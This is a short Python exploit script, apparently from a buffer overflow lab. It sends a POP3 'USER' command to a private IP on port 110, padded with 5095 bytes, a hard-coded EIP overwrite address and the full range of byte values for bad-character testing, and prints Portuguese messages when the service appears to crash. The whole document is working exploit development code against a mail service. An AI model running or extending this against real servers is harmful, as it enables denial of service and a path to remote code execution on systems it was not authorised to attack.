import socket
import time

target = "192.168.0.15"
port = 110

buffer = b"A" * 5095
eip = b"\x23\x49\xa1\x0f"
badchars = b""

for i in range(1, 256):
    badchars += bytes([i])

payload = buffer + eip + badchars

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((target, port))

banner = s.recv(1024)
if not banner:
	print("[!] Sem banner. Serviço pode ter crashado.")

s.send(b"USER " + payload + b"\r\n")
response = s.recv(1024)

if not response:
	print("[!] Sem resposta no USER. Possível crash.")

s.close()

